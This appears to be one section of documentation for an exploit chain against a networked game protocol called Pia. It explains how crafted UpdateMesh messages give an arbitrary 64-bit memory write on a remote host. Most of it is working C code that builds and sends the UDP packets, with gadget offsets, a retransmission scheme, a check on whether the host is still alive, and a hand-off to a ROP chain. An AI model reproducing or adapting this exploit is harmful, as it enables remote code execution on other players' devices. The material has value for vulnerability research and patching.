# 02 — Arbitrary 64-bit write (Pia UpdateMesh AAW)

Once the CommitF4 UpdateMesh (`pkt8=1, pkt1=3`) job is seeded and station3 exists, arbitrary
64-bit writes are sent as compact messages in one Pia plaintext.

## Packet layout (`send_aaw_batch` in `exploit/main.c`)

```c
// msg1: flags 0x1F explicit (proto 0x18 port 0, dest host_const, src station2 const)
// payload SetF4: pkt8=2, pkt9=0x2c (writes job+f4=1), N=0, counter 0x1f
plain[o++] = 0x1F;
wr_be16(plain + o, 12); o += 2;
plain[o++] = 0x18; /* proto; 3 port bytes 0 */
wr_be64(plain + o, st->host_const); o += 8;
wr_be64(plain + o, src_id); o += 8;
u8 sf[12] = { 0x20, 1, 0, 0, 0,0,0,0x1f, 2, 0x2c, 0, 0 };

for (int i = 0; i < n; i++) {              // up to 12 messages per UDP packet
    u32 ctr = (*counter)++;
    u8 payload[108] = {0};
    payload[0] = 0x20; payload[1] = 1;     // pkt1=1, pkt2=0
    wr_be32(payload + 4, ctr);             // strictly increasing update counter
    payload[8] = 2; payload[9] = 0;        // pkt8=2 (B-grid), state index 0
    payload[10] = 1; payload[11] = 28;     // N=1, base index 28
    u8 *e = payload + 12;                  // entry: native little-endian qwords
    wr_le64(e + 0x00, main_base + (0x507f668ULL - 0x10ULL)); // C wrapper
    wr_le64(e + 0x10, values[i]);
    wr_le64(e + 0x18, main_base + 0x3222270ULL);             // write gadget
    wr_le64(e + 0x28, targets[i]);
    e[0x3e] = 0;
    plain[o++] = 0x02;                     // inherit proto/port/dest/src
    wr_be16(plain + o, 108);
    memcpy(plain + o, payload, 108);
    o += 108; while (o % 4) plain[o++] = 0;
}
padded = (o + 15) & ~15;
pia_build_raw_plaintext_packet(st, plain, padded, pkt, sizeof(pkt), &pktlen, 0, 0);
sendto(fd, pkt, pktlen, 0, dst, sizeof(*dst));
```

## Delivery reliability in the job framework

- `step240` sends each batch **4 times** with 30 ms spacing (same targets/values, counters
  incrementing), advancing the write index after the 4th copy.
- After all writes, `step244/245` sends a `StationProtocol` alive probe and waits for the denial
  echo; if the host stops responding the job aborts with `HOST DIED during AAW writes`.
- Then `send_clean_final` fires the clean-return chain (see `03_clean_return_rop.md`).

## Raw single writes

The same `send_aaw_batch(..., n=1)` entry point is used by the held endpoint to arm/reset
`SC_SLOT_WCALL` with single packets and to program RPC argument slots.
